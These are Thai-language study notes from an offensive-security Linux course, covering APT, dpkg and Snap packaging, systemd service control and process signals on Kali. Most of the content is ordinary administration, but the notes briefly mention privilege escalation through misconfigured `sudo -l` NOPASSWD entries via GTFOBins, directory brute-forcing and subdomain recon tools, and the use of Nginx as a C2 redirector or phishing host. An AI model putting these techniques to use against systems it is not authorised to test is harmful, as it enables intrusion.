#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **สถาปัตยกรรมสิทธิ์ผูกติดกับตัวเลข UID (`UID 0` is King):** ในระบบ Linux อำนาจไม่ได้ขึ้นกับชื่อ `"root"` แต่ผูกกับหมายเลข UID — บัญชีใดที่มี `UID 0` จะมีอำนาจระดับ Root ทันทีในสายตา Kernel
2. **การแยกข้อมูลสาธารณะและข้อมูลลับ (`/etc/passwd` vs `/etc/shadow`):** `/etc/passwd` เปิดอ่านได้ทั่วไป (`644`) เพื่อให้ทุกโปรแกรมแปลง UID/GID เป็นชื่อได้ ส่วน Salted Hash ถูกแยกไปเก็บใน `/etc/shadow` (`640`/`600`) เพื่อป้องกัน Offline Cracking
3. **เส้นทาง PrivEsc จาก `sudo -l`:** การยกระดับสิทธิ์ไม่ได้แปลว่าต้องเจาะ Kernel เสมอไป — บ่อยครั้งเพียงแค่ตรวจ `sudo -l` เพื่อหาสิทธิ์ `NOPASSWD:` ที่ตั้งค่าไว้หละหลวม ก็สามารถต่อยอดผ่าน GTFOBins ขึ้นเป็น Root ได้ทันที

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **`usermod -G` ขาด `-a`:** สั่ง `usermod -G sudo user` โดยไม่มี `-a` จะลบกลุ่มเสริมเดิมของ User นั้นทิ้งทั้งหมดทันที
2. **`useradd` ขาด `-m` & `su` ขาด `-`:** `useradd` ไม่สร้าง Home Directory ให้อัตโนมัติ ส่วน `su user` (ไม่มีขีด) ยังใช้ `$PATH` และตัวแปรของ User เดิมค้างอยู่ เสี่ยงต่อ Path Hijacking
3. **ห้ามแก้ `/etc/sudoers` ตรง ๆ & กับดัก GNU Permutation:** แก้ `/etc/sudoers` ต้องผ่าน `sudo visudo` เสมอ และควรวาง Options ไว้หน้า Target (`คำสั่ง [Options] <Target>`) เพื่อให้สคริปต์พกพาข้ามระบบ Unix/BSD ได้ไม่ Error

---

## Module 05: Package Management & Tool Installations
- **Status:** ✅ Completed
- **Core Concept:** การติดตั้ง อัปเดต และจัดการ Toolchain บน Debian/Kali ผ่าน APT, Debian `.deb` packages, Git source compilation และ Python PIP

### 📝 Key Notes & Mindset
- `apt update` ไม่ได้อัปเกรดโปรแกรม แต่คือการ 'ดาวน์โหลดรายการ Package ล่าสุด' จาก Repository (`/etc/apt/sources.list`)
- `apt upgrade` คือการ 'ติดตั้งเวอร์ชันใหม่' จริง ๆ ให้กับโปรแกรมในเครื่อง

### 💻 Essential Commands
```bash
# เปิดคู่มือช่วยเหลือและสรุป Option ของคำสั่ง APT (-h = help, ไม่จำเป็นต้องใช้ sudo)
apt -h

# แก้ไขคลังแพ็กเกจอย่างปลอดภัย (เปิดแก้ /etc/apt/sources.list พร้อมตรวจเช็ค Syntax อัตโนมัติ)
sudo apt edit-sources

# อัปเดตรายชื่อแพ็กเกจและอัปเกรดระบบ
sudo apt update && sudo apt upgrade -y
sudo apt full-upgrade -y        # อัปเกรดระบบเต็มรูปแบบ (ยอมลบ/ลง Dependency ใหม่ที่ขัดแย้งกัน เหมาะกับ Kali Rolling)

# ค้นหาและตรวจสอบข้อมูลแพ็กเกจในคลัง
apt search nmap                 # ค้นหาเครื่องมือในคลัง (Search by name/description)
apt show nmap                   # ส่องดูรายละเอียดเชิงลึก (เวอร์ชัน, Dependencies, ผู้พัฒนา)
apt list                        # แสดงรายชื่อแพ็กเกจทั้งหมดในคลัง

# ตรวจสอบแพ็กเกจที่ติดตั้งอยู่ในเครื่อง และกรองหาแพ็กเกจเป้าหมาย
apt list --installed
apt list --installed | grep ^nmap       # กรองเฉพาะแพ็กเกจที่ชื่อขึ้นต้นด้วย nmap (สัญลักษณ์ ^)

# ติดตั้งและถอนการติดตั้งแพ็กเกจจากคลัง APT
sudo apt install -y gobuster    # ติดตั้งเครื่องมือ Brute-force ล่า Directory/DNS สาย OffSec
sudo apt install -y seclists    # ติดตั้งคลังแสง Wordlists & Payloads มาตรฐานสากล (อยู่ที่ /usr/share/seclists)
sudo apt remove <package_name>  # ถอนการติดตั้งโปรแกรม (แต่ยังคงไฟล์ Config ไว้ในระบบ)
sudo apt purge -y <package_name> # ถอนการติดตั้งโปรแกรมพร้อมล้างไฟล์ Config ทิ้งทั้งหมด

# สำรวจและติดตั้งแพ็กเกจระดับ Low-level ผ่านไฟล์ .deb (Modern vs Legacy)
dpkg -l                         # แสดงรายการแพ็กเกจทั้งหมดในฐานข้อมูล dpkg (ขึ้นต้นด้วยสถานะ ii)
dpkg -l | grep nmap             # ค้นหาแพ็กเกจ nmap (ไม่ใช้ ^ เพราะมีคอลัมน์สถานะ ii นำหน้าชื่อ)
sudo apt install ./<filename>.deb # [Modern แนะนำ] ติดตั้งไฟล์ .deb ในเครื่องพร้อมดึง Dependencies ให้อัตโนมัติ
sudo dpkg -i <filename>         # [Legacy] ติดตั้งไฟล์ .deb โดยตรง (หากขาด Dependency ต้องแก้ด้วยคำสั่งล่าง)
sudo apt --fix-broken install -y   # ซ่อมแซมและดึง Dependencies ที่ค้างให้สมบูรณ์หลังใช้ dpkg

# จัดการแพ็กเกจผ่าน Aptitude (Interactive Terminal UI พร้อมตัวช่วยแก้ Dependency ขัดแย้ง)
sudo aptitude                   # เปิดอินเทอร์เฟซแบบเมนูใน Terminal (TUI)
sudo aptitude install <package> # ติดตั้งพร้อมระบบเสนอทางเลือกแก้ปัญหาไลบรารีชนกัน

# ติดตั้งและเปิดใช้งานระบบ Universal Package ผ่าน Snap
sudo apt install -y snapd       # ติดตั้งระบบ Snap (แพ็กเกจชื่อ snapd ย่อมาจาก Snap Daemon ไม่ใช่ snap)
sudo systemctl enable --now snapd.socket # เปิดการทำงานของ Snap daemon socket ทันที
sudo ln -s /var/lib/snapd/snap /snap    # สร้าง Symlink เชื่อมพาธมาตรฐานสำหรับโปรแกรมแบบ --classic บน Debian/Kali
sudo snap install --classic code # ติดตั้ง VS Code แบบปลดล็อก Sandbox (--classic เพื่อให้เข้าถึงระบบไฟล์ได้)

# การอัปเดตแอปพลิเคชันเฉพาะตัว (ตัวอย่าง: VS Code ตามช่องทางที่เลือกติดตั้ง)
sudo apt update && sudo apt --only-upgrade install code -y # อัปเดตเฉพาะ VS Code (สำหรับผู้ที่ลงผ่าน .deb / APT Repo)
sudo snap refresh code          # สั่งอัปเดตเฉพาะ VS Code ผ่าน Snap (หรือ sudo snap refresh เพื่ออัปเดตทั้งหมด)
sudo snap revert code           # ย้อนกลับ (Rollback) ไปเวอร์ชันก่อนหน้าทันทีหากอัปเดตใหม่มีปัญหา

# จัดการเครื่องมือจากภายนอก (Git & Python Toolchain)
git clone https://github.com/fleetcaptain/Turbolist3r.git # โคลนคลังโค้ดเครื่องมือสาย Recon จาก GitHub
cd Turbolist3r                                           # เข้าสู่โฟลเดอร์ของเครื่องมือก่อนรัน
pip3 install -r requirements.txt                         # ติดตั้ง Python Dependencies ตามรายการในไฟล์

# จัดการข้อจำกัด Externally Managed Environment บน Kali ยุคใหม่ (PEP 668):
pip3 install -r requirements.txt --break-system-packages # บังคับติดตั้งลงระดับระบบโดยตรง (เหมาะกับ VM ทดสอบ/CTF)
python3 -m venv .venv && source .venv/bin/activate && pip install -r requirements.txt # หรือสร้าง Virtual Environment แยกเพื่อความสะอาด

# เรียกใช้งานสคริปต์เครื่องมือ OffSec (ตัวอย่าง: TurboList3r สแกนหา Subdomain)
python3 turbolist3r.py -h           # แสดงคู่มือการใช้งานและ Flags ทั้งหมด (-h = --help)
python3 turbolist3r.py -d <domain>  # สั่งสแกนหา Subdomain ของโดเมนเป้าหมาย (-d = --domain เช่น example.com)
```

- **กลไก APT & `aptitude` (`upgrade` vs `full-upgrade` & Dependency Hell):**
  - `apt upgrade`: อัปเกรดเฉพาะแพ็กเกจที่ไม่ต้องถอนการติดตั้งแพ็กเกจเดิมออก (ปลอดภัย ไม่ลบของเก่า)
  - `apt full-upgrade` (`dist-upgrade`): จัดการ Dependency ใหม่เต็มรูปแบบ ยอมลบของเก่าที่ขัดแย้งหรือเพิ่ม Dependency ใหม่ได้ (เหมาะกับ Rolling Release อย่าง Kali Linux)
  - **`aptitude` (TUI + Heuristic Resolver):** มีหน้าต่างเมนู (`sudo aptitude`) และอัลกอริทึมคำนวณทางเลือกแก้ Dependency Conflicts ทีละขั้นเมื่อ `apt` ยอมแพ้
- **สถาปัตยกรรม Snap Packages (`snapd`, `--classic` & Symlink `/snap`):**
  - ชื่อแพ็กเกจคือ `snapd` (Snap Daemon) ห้ามสั่ง `apt install snap` (เป็นโปรแกรมพันธุศาสตร์โมเลกุล)
  - Snap รวมตัวโปรแกรม+Dependencies ไว้ใน `.snap` ก้อนเดียว ปกติรันใน **Strict Confinement** (Sandbox) — IDE/Editor อย่าง VS Code ต้องใส่ `--classic` เพื่อปลดล็อกให้เข้าถึงไฟล์ระบบและเทอร์มินัลได้
  - บน Debian/Kali ระบบเก็บ Snap ไว้ที่ `/var/lib/snapd/snap` แต่แอปแบบ `--classic` มัก Hardcode พาธ `/snap/...` จึงต้องเชื่อมด้วย `sudo ln -s /var/lib/snapd/snap /snap`
- **ช่องทางการติดตั้งและอัปเดต VS Code บน Linux (5-Way Matrix):**

  | วิธีการติดตั้ง | คำสั่ง / กลไกหลัก | จุดเด่น / พฤติกรรมระบบ | แนวทางการอัปเดต (Update Lifecycle) |
  |---|---|---|---|
  | **1. Official `.deb`** *(แนะนำที่สุด)* | `sudo apt install ./code.deb` | โหลดจาก [code.visualstudio.com](https://code.visualstudio.com); ตัวติดตั้งนำเข้า GPG key และสร้าง `/etc/apt/sources.list.d/vscode.list` ให้อัตโนมัติ | `sudo apt update && sudo apt upgrade -y` หรือเฉพาะตัวด้วย `--only-upgrade install code -y` |
  | **2. Microsoft APT Repo** | `sudo apt install code` | ผูก GPG Key และคลัง Repo ด้วยตนเอง เหมาะกับ Automation/CI | `sudo apt update && sudo apt upgrade` |
  | **3. Snap Package** | `sudo snap install --classic code` | จบในคำสั่งเดียว รวม Dependencies ในตัว ไม่ต้องตั้งค่า Repo | Auto-update วันละ 4 ครั้ง หรือ `sudo snap refresh code` (ถอยกลับด้วย `sudo snap revert code`) |
  | **4. VSCodium** *(สาย OffSec/Privacy)* | `sudo apt install codium` | Open-Source 100% ตัด Telemetry และ Tracking ของ Microsoft ออกทั้งหมด | อัปเดตผ่านคลัง Repo ของ VSCodium |
  | **5. Tarball (`.tar.gz`)** | แตกไฟล์ `tar -xzf ...` | รันตรงแบบ Portable ไม่ยุ่งกับสิทธิ์ OS | โหลดทับไฟล์เดิมด้วยตนเอง (Manual Update) |
- **วงจรติดตั้งเครื่องมือ Git & Python (`pip3`, PEP 668 & SecLists):**
  - **OffSec Git-to-Run Pipeline:** `git clone https://github.com/fleetcaptain/Turbolist3r.git` ➔ `cd Turbolist3r` ➔ `pip3 install -r requirements.txt` ➔ `python3 turbolist3r.py -h` ➔ `python3 turbolist3r.py -d target.com` *(TurboList3r ใช้สแกนหา Subdomain จาก Search Engines และฐานข้อมูลสาธารณะเช่น crt.sh, VirusTotal)*
  - **PEP 668 (`error: externally-managed-environment`):** บน Debian 12/Kali ยุคใหม่ห้าม `pip3 install` ลงระบบตรง ๆ เพื่อกันตีกับ APT — แก้ได้ 2 ทาง: (1) **Clean:** สร้าง `python3 -m venv .venv && source .venv/bin/activate` หรือ (2) **Tactical Fast (VM/CTF):** เติม `--break-system-packages`
  - **Tools vs. SecLists:** เครื่องมือ Brute-force (`gobuster` ฯลฯ) ต้องใช้คู่กับ Wordlist มาตรฐานสากลอย่าง **SecLists** (`sudo apt install -y seclists` เก็บที่ `/usr/share/seclists/`)

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **สถาปัตยกรรม 2 ระดับชั้นของ Package Manager (Low-level vs High-level):** `dpkg` เป็นกรรมกรหน้างานที่แตกและลงไฟล์ `.deb` เดี่ยว ๆ แต่มองหา Dependency เองไม่เป็น ส่วน `apt` / `aptitude` เป็นสถาปนิกที่ติดต่อ Repo คำนวณกราฟ Dependency ดาวน์โหลดให้ครบแล้วส่งต่อให้ `dpkg` ติดตั้งตามลำดับ
2. **Design Pattern เดียวกันในระดับภาษาโปรแกรม:** โลกของภาษาเขียนสคริปต์ใช้รูปแบบเดียวกัน เช่น **Python ➔ `pip`** (`requirements.txt` จาก PyPI) และ **Ruby ➔ `gem`** (เครื่องมือสาย OffSec เช่น WPScan และ Metasploit)
3. **OffSec Toolchain Mindset:** เครื่องมือใหม่มักไม่อยู่ใน APT แต่อยู่บน GitHub — ต้องแยกให้ออกทันทีว่าเป็น **Python** (`pip` / `venv`), **Ruby** (`gem`), **`.deb`** (`apt install ./...`), หรือ **Snap** (`--classic`) เพื่อสร้างคลังอาวุธบน Kali ได้เร็วและไม่พัง

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **กับดัก Regex `^` ระหว่าง `apt list` vs `dpkg -l`:** `apt list --installed` ขึ้นต้นบรรทัดด้วยชื่อแพ็กเกจ (`nmap/...`) จึงใช้ `grep ^nmap` ได้ แต่ `dpkg -l` มีคอลัมน์สถานะ `ii  nmap` นำหน้า ทำให้ `grep ^nmap` หาไม่เจอ ต้องใช้ `grep nmap` หรือ `grep "^ii  nmap"`
2. **ติดตั้ง `.deb` ต้องใช้ `./` ผ่าน `apt`:** ใช้ `sudo apt install ./file.deb` แทน `dpkg -i` เพื่อให้ดึง Dependencies อัตโนมัติ (ต้องมี `./` นำหน้าเสมอเพื่อบอก APT ว่าเป็นไฟล์ในเครื่อง ไม่ใช่ชื่อแพ็กเกจใน Repo)
3. **PEP 668 & Snap Symlink บน Kali:** อย่าฝืนลง `pip3` ระดับระบบโดยไม่รู้ตัว (เลือก `venv` หรือ `--break-system-packages`) และอย่าลืม `sudo ln -s /var/lib/snapd/snap /snap` หากใช้ Snap `--classic` บน Debian/Kali
---

## Module 06: Systemd Services & Daemon Management
- **Status:** ✅ Completed
- **Core Concept:** การควบคุม Background Services (Daemons) บน Linux: การเปิด Web server, SSH, Database และการทำให้ Service รันอัตโนมัติเมื่อ Boot

### 📝 Key Notes & Mindset
- **Boot Chain:** `Boot ➔ Kernel ➔ Systemd (PID 1)` — เมื่อเคอร์เนลบูตเสร็จ จะเรียก Systemd มารับช่วงต่อเพื่อ Mount File System และสั่งรัน Services ทั้งหมดผ่านกลไก **Forking**
- `systemd` ทำหน้าที่เป็น Service Manager ("Master Daemon / Boss of the Daemons") โดยมองทุกทรัพยากรในระบบเป็น **"Units"** (โดย Daemons จะอยู่ในประเภท `.service`)
- การควบคุม Units ทำผ่านรีโมตคำสั่ง **`systemctl`** (ตรวจ `status` / `is-active` / `is-enabled`, สั่ง `start`/`stop`/`restart`, `reload-or-restart`, และตั้ง `enable`/`disable`)
- การตรวจสถานะ (`sudo systemctl status <service>`): ควรใส่ `sudo` เพื่อปลดล็อกให้อ่าน Log เหตุการณ์ล่าสุดท้ายคำสั่งได้อย่างครบถ้วน ไม่ถูกตัดทอนตามสิทธิ์ความปลอดภัย

### 💻 Essential Commands
```bash
# ตรวจสอบสถานะของ Service (ใส่ sudo เพื่อแสดงข้อความ Log ล่าสุดแบบเต็ม ไม่ถูกซ่อน)
sudo systemctl status ssh        # ตรวจสอบสถานะ SSH (บน Debian/Kali สั่ง ssh หรือ sshd ก็ได้ผลลัพธ์เดียวกัน)

# ตรวจสอบสถานะแบบกระชับ (Clean Output สำหรับงาน Bash Scripting / Automation - ไม่ต้องใช้ sudo)
systemctl is-active ssh          # ถามว่า "กำลังรันอยู่ไหม?" (คืนค่า active หรือ inactive / exit code 0 เมื่อรันอยู่)
systemctl is-enabled ssh         # ถามว่า "เปิดอัตโนมัติตอนบูตไหม?" (คืนค่า enabled หรือ disabled / exit code 0 เมื่อเปิด)

# เริ่มต้น / หยุด / รีสตาร์ท / โหลดคอนฟิกใหม่แบบยืดหยุ่น (Graceful reload fallback)
sudo systemctl start ssh
sudo systemctl stop ssh
sudo systemctl restart ssh
sudo systemctl reload-or-restart sshd # โหลดคอนฟิกใหม่โดยไม่ตัดการเชื่อมต่อ (ถ้า service รองรับ reload) หรือ restart ให้อัตโนมัติหากไม่รองรับ

# สั่งให้ Service รันอัตโนมัติทุกครั้งที่เปิดเครื่อง (Enable) / ปิดการรันอัตโนมัติ (Disable)
sudo systemctl enable ssh
sudo systemctl disable ssh
sudo systemctl enable --now ssh   # คำสั่งคอมโบระดับ Pro: สั่ง enable ให้เริ่มตอนบูต พร้อมกับ start ทันที ณ วินาทีนั้น

# คำสั่งยุคดั้งเดิม (SysVinit Wrapper - ปัจจุบันส่งต่อไปหา systemctl เบื้องหลังให้อัตโนมัติ)
sudo service ssh start            # เทียบเท่า sudo systemctl start ssh (พบบ่อยในบทความและสคริปต์รุ่นเก่า)
sudo service ssh status           # เทียบเท่า sudo systemctl status ssh

# ส่องดู Units ทั้งหมดในระบบ (Unfiltered View: รวม Service, Socket, Mount, Device ฯลฯ)
systemctl list-units

# ส่องดูเฉพาะ Background Daemons ด้วยชอร์ตแฟล็ก -t (เทียบเท่า --type=service)
systemctl list-units -t service                         # ดู Services ทั้งหมดที่โหลดอยู่ใน RAM
systemctl list-units -t service --state=running         # กรองดูเฉพาะ Daemons ที่กำลังรันอยู่จริง
systemctl list-units -t service --state=failed          # ท่าสเกาต์หา Service ที่แครช/พัง เพื่อแก้ปัญหาทันที

# ส่องไฟล์ Unit ติดตั้งบนดิสก์ (/lib/systemd/system/ และ /etc/systemd/system/) เพื่อตรวจสถานะการบูต
systemctl list-unit-files -t service                    # ดูสถานะการบูต (enabled/disabled/masked) ของทุก Service
systemctl list-unit-files | grep ssh                    # ค้นหา Service เป้าหมายว่าติดตั้งอยู่ไหม และบูตอัตโนมัติหรือไม่
systemctl list-unit-files "ssh*"                        # ค้นหาด้วย Pattern Matching ในตัวโดยไม่ต้องต่อท่อ grep

# ตรวจสอบและวิเคราะห์ Log ของ Service เมื่อเกิดปัญหา (Troubleshooting)
sudo journalctl -u ssh -f                         # ดู Live Log แบบเกาะติดเรียลไทม์ (-f = follow)
sudo journalctl -xe                              # ส่องข้อผิดพลาดระบบท้ายสุด (-e) พร้อมแคตตาล็อกอธิบายสาเหตุเชิงลึก (-x)
sudo journalctl -xeu nginx                       # กรองดูเฉพาะข้อผิดพลาดของ Service เป้าหมาย (เช่น nginx)

# แก้ปัญหาเมื่อ Logging Daemon ค้าง / Log ไม่ยอมบันทึก
sudo systemctl restart systemd-journald          # รีสตาร์ทตัวบริการจัดเก็บ Log ของ Systemd เมื่อ journalctl ค้างหรือว่างเปล่า

# ตรวจสอบ Process ที่รันอยู่เบื้องหลังในตาราง Kernel Process Table
ps aux | grep <process_name>    # ค้นหา Process ตามชื่อทั่วไป
ps aux | grep [s]shd            # ค้นหา SSH Daemon โดยไม่ติดบรรทัด grep ตัวเอง (ใช้ [ ] ครอบตัวอักษรแรก)
ps aux | grep [s]ubl            # ค้นหา Sublime Text (หรือ ps aux | grep [n]ano)
pgrep -a sshd                   # ทางเลือกระดับ Pro: ใช้ pgrep หา PID และชื่อคำสั่งโดยตรง ไม่ต้องต่อท่อ grep

# ส่องแผนผังต้นไม้ลำดับชั้น Process Tree (มองเห็น Systemd เป็นรากเหง้า PID 1 แตกกิ่งก้านสู่ Daemons)
pstree                          # แสดงโครงสร้างต้นไม้ความสัมพันธ์ของทุก Process (Parent-Child)
pstree -p                       # แสดงแผนผังต้นไม้พร้อมกำกับเลข PID (พิสูจน์เชิงประจักษ์ว่า systemd คือ PID 1)
```

- **Daemons & Systemd Architecture:**
  - **Daemons:** โปรแกรมที่รันเบื้องหลังอย่างต่อเนื่อง (ไม่มี TTY ควบคุมหน้าจอ) เพื่อดักฟัง/ประมวลผลงาน เช่น `apache2`, `sshd`, `snapd` — มักลงท้ายด้วย **`d`** (`systemd`, `sshd`, `crond`)
  - **`systemd` & `systemctl`:** หลัง Kernel บูตเสร็จจะเรียก `systemd` (`PID 1`, "Boss of the Daemons") มา Mount Filesystem และ Fork ปลุก Services ทั้งหมด ส่วน `systemctl` คือ CLI รีโมตคอนโทรลสำหรับสั่งงาน `systemd` (พิสูจน์โครงสร้างต้นไม้ได้ด้วย `pstree -p`)
- **Systemd Units & สถานะ (`status`, `is-active`, `is-enabled`, `list-units` vs `list-unit-files`):**
  - **ประเภท Unit:** `.service` (Daemons), `.socket` (IPC/Network Socket ปลุก Service เช่น `snapd.socket`), `.target` (จัดกลุ่มสถานะระบบ เช่น `multi-user.target`, `graphical.target`), `.timer` (งานตามเวลาแทน Cron), `.mount` (จุดเชื่อมต่อ Filesystem) — ใช้ `-t service` เพื่อกรองดูเฉพาะ Daemons
  - **`status` vs `is-active` vs `is-enabled`:** `status` แสดงข้อมูลละเอียดสำหรับคนอ่าน (ใส่ `sudo` เพื่อดู Log ครบ) · `is-active` เช็กสถานะรันปัจจุบัน (`active`/`inactive` + Exit Code `0`) · `is-enabled` เช็กการเปิดอัตโนมัติตอนบูต (`enabled`/`disabled`) *(Service อาจ `enabled` ตอนบูต แต่ `inactive` ในตอนนี้ได้)*
  - **`list-units` (RAM) vs `list-unit-files` (Disk):** `list-units` ดูเฉพาะ Unit ที่โหลดอยู่ใน RAM (เพิ่ม `--state=failed` เพื่อหาตัวพัง) ส่วน `list-unit-files` ส่องไฟล์ทั้งหมดบนดิสก์ (`/lib/systemd/system/`, `/etc/systemd/system/`) โดยมีสถานะสำคัญ: `enabled` (มี Symlink ใน Boot Target), `disabled`, `static` (ไม่มี `[Install]` ถูกตัวอื่นเรียกใช้), **`masked`** (Symlink ไปที่ `/dev/null` ล็อกตายห้าม `start`/`enable` เด็ดขาด), `alias` (เช่น `sshd.service ➔ ssh.service`)
- **การรีโหลด, Wrapper และ Distro Naming (`reload-or-restart`, `service`, `ssh` vs `sshd`):**
  - **`reload-or-restart`:** `restart` จะ Kill แล้วเปิดใหม่ (ตัด Session ทันที) · `reload` ส่ง SIGHUP โหลด Config ใหม่แบบ Zero-downtime (ใช้ได้เฉพาะ Service ที่รองรับ) · `reload-or-restart` ปลอดภัยสุด: ลอง `reload` ก่อน ถ้าไม่รองรับหรือยังไม่รันจึงค่อย `restart`
  - **`service` (SysVinit Compatibility Wrapper):** `sudo service ssh start` บน Linux ยุคใหม่จะถูกแปลงส่งต่อไปยัง `systemctl start ssh.service` อัตโนมัติ *(ต่างที่ตำแหน่ง: `service <name> <action>` vs `systemctl <action> <name>`)*
  - **`ssh` (Client) vs `sshd` (Daemon) & Distro Naming:** `ssh` (`/usr/bin/ssh`) คือตัวโทรออก ส่วน `sshd` (`/usr/sbin/sshd`) คือ Daemon รับสายบนพอร์ต 22 — Debian/Ubuntu/Kali ตั้งชื่อไฟล์ Unit ว่า `ssh.service` (และมี alias `sshd.service`) ส่วน RedHat/CentOS/Fedora/Arch ตั้งชื่อ `sshd.service` แต่ใน RAM (Process Table) จะเป็น `sshd` เสมอ
- **Process Table & Filter (`ps aux` vs `ps -aux`, `grep [n]ano` & `pgrep`):**
  - **`ps aux` (BSD Style ไม่มีขีด):** `a` ทุกโปรเซสที่มี tty, `u` แสดง User/CPU/RAM, `x` โปรเซสเบื้องหลังไร้ tty — ห้ามพิมพ์ `ps -aux` (มีขีด) เพราะเป็นไวยากรณ์ System V (`-u` จะนึกว่าหา User ชื่อ `x` จนขึ้น Warning)
  - **กลไก `grep [n]ano`:** `ps aux | grep nano` จะติดบรรทัดของตัวคำสั่ง `grep nano` เองมาด้วย — การใส่ก้ามปู `[n]ano` (Regex Character Class) ยังแมตช์คำว่า `nano` ได้เหมือนเดิม แต่สตริงที่ `grep` รันอยู่คือ `[n]ano` จึงไม่แมตช์ตัวเอง (ใช้ได้กับทุก Process เช่น `[s]shd`, `[s]ubl`, `[a]pache2`, `[p]ython`) หรือใช้ `pgrep -a <name>` เพื่อค้นหาจาก Kernel โดยตรง
- **กรณีศึกษา Nginx, `journalctl -xe` & Host-to-VM SSH:**
  - **Nginx & Port 80 Conflict:** Nginx (Engine-X) เป็น Web Server/Reverse Proxy แบบ Event-Driven (สาย OffSec นิยมใช้เป็น C2 Redirector/Phishing Host) — หาก `sudo systemctl start nginx` พัง มักเพราะ Port 80 ชนกับ `apache2` (`Address already in use`)
  - **`journalctl -xe` & `systemd-journald`:** `-x` ดึงคำอธิบายแคตตาล็อก, `-e` กระโดดไปบรรทัดท้ายสุด — หากขึ้นว่างเปล่า (*No entries*) แสดงว่า Daemon เก็บ Log ค้าง ให้กู้ด้วย `sudo systemctl restart systemd-journald` แล้วสั่ง `start nginx` และเช็ก `journalctl -xe` ใหม่
  - **SSH Host (Windows) ➔ Guest VM (Kali):** ฝั่ง Kali รัน `sudo systemctl enable --now ssh` แล้วดู IP ด้วย `ip a` → ฝั่ง Windows พิมพ์ `ssh kali@<IP>`

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **Systemd Boot Chain & Hierarchy (`Boot ➔ Kernel ➔ systemd [PID 1]`):** `systemd` คือรากแก้วของ Userspace ที่รับช่วงต่อจาก Kernel เพื่อ Mount Filesystem และ Fork แตกหน่อ Daemons ทั้งระบบ โดยมี `systemctl` เป็นรีโมตสั่งการ
2. **Observability Triangle (3 เลนส์ส่องระบบ):** ดูภาพการจัดการผ่าน `systemctl status` ➔ ยืนยันตัวตนจริงใน RAM ผ่าน `ps aux | grep [n]ame` (หรือ `pgrep -a`) ➔ ไล่สืบสาเหตุพังผ่าน `journalctl -xe`
3. **ความต่างระหว่าง Unit Name กับ Kernel Process:** ชื่อ Service/Unit (`ssh.service` vs `sshd.service`) ขึ้นอยู่กับค่าย Distro แต่ชื่อ Binary ที่รันใน Process Table (`sshd`) จะเหมือนกันเสมอ

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **`ps aux` (ไม่มีขีด) vs `ps -aux` (มีขีด):** ไวยากรณ์ BSD (`ps aux`) ห้ามเติม `-` นำหน้า มิฉะนั้นระบบจะตีความเป็น System V `-u` และแจ้ง Warning
2. **`grep` Self-Match & `reload-or-restart`:** ใช้ Regex Bracket `[n]ame` หรือ `pgrep -a` เพื่อไม่ให้ `grep` จับตัวเอง และเลือก `reload-or-restart` แทน `restart` เพื่อเลี่ยงการตัด SSH Session กลางอากาศ
3. **เมื่อ `journalctl -xe` ว่างเปล่า:** ตัวเก็บ Log อย่าง `systemd-journald` ก็เป็น Daemon เช่นกัน — ถ้าระบบเงียบผิดปกติ ให้ `sudo systemctl restart systemd-journald` ก่อนสืบสวนต่อ

---

## Module 07: Process Monitoring & Signal Handling
- **Status:** ✅ Completed
- **Core Concept:** การส่องและควบคุม Process: เข้าใจ Process IDs (PID), ทรัพยากร CPU/RAM และการส่งสัญญาณฆ่า Process ด้วย Signals (`SIGTERM` vs `SIGKILL`)

### 📝 Key Notes & Mindset
- ทุก Process มี PID และ Parent PID (PPID) สื่อสารและควบคุมกันผ่าน **Signals** (เช่น `SIGINT 2`, `SIGTERM 15`, `SIGTSTP 20`, `SIGKILL 9`)
- การทำงานใน Terminal แบ่งเป็น **Foreground** (ยึดหน้าจอ) และ **Background** (รันหลังฉากด้วย `&` ควบคุมสลับสถานะด้วย `jobs`, `fg`, `bg`)
- Signal 15 (`SIGTERM`) คือคำขอให้ปิดตัวลงอย่างสุภาพ (Graceful) ส่วน Signal 9 (`SIGKILL`) คือคำสั่งประหารเด็ดขาดโดยเคอร์เนล 100% ปฏิเสธไม่ได้

### 💻 Essential Commands
```bash
# ส่อง Process เฉพาะของ Terminal เซสชันปัจจุบัน (Default TTY Scope)
ps                              # แสดงเฉพาะโปรเซสที่ผูกกับหน้าต่าง Terminal ปัจจุบัน (เช่น bash, ps)

# ส่อง Process ทั้งหมดของ User ที่ระบุ (System V Syntax)
ps -u <username>                # กรองดูทุกโปรเซสของ User คนใดคนหนึ่ง (เช่น ps -u kali หรือ ps -u root)
ps -u <username> | grep <name>  # กรองดูโปรเซสของ User แล้วค้นหาโปรแกรมเป้าหมาย (เช่น ps -u kali | grep firefox)

# ส่อง Process ทั้งหมดในระบบแบบละเอียดข้ามทุก User และ Daemons (BSD Style Snapshot)
ps aux
ps aux | grep apache

# ควบคุม Foreground และ Background (Job Control)
ping -c 100 8.8.8.8             # รัน Foreground (ยึดหน้าจอ) ยิง ICMP 100 ครั้ง (-c = count บน Linux ยิงไม่สิ้นสุดถ้าไม่จำกัด)
# [กด Ctrl + Z]                 # พักงานหน้าจอชั่วคราว (ส่งสัญญาณ SIGTSTP ขึ้นสถานะ [1]+ Stopped)
jobs                            # ดูรายการ Background Jobs ทั้งหมดใน Terminal เซสชันนี้ (แสดงสถานะ Stopped/Running)
jobs -l                         # ดูรายการ Background Jobs พร้อมแสดงหมายเลข PID
bg %1                           # สั่งให้ Job ลำดับที่ 1 (หรือ bg 1) รันต่อใน Background ทันทีโดยไม่ยึดหน้าจอ
fg %1                           # ดึง Job ลำดับที่ 1 กลับขึ้นมาหน้าจอ (Foreground) -> จึงจะสามารถกด Ctrl + C เพื่อฆ่าได้
kill %1                         # ทางเลือก: สั่งฆ่า Job ลำดับที่ 1 ใน Background โดยตรงโดยไม่ต้องดึงขึ้นมาหน้าจอ
ping -c 100 8.8.8.8 &           # รัน Background ตั้งแต่แรกด้วย & (ปล่อยคืน prompt ทันที คืนค่า [Job_ID] PID)

# ส่อง Process แบบ Interactive Live Monitor
top
htop

# ค้นหา PID ของ Process ตามชื่อ (Process Grep)
pgrep <name>                    # คืนค่าเฉพาะเลข PID เพียวๆ (เหมาะส่งต่อให้ Script หรือคำสั่งอื่น)
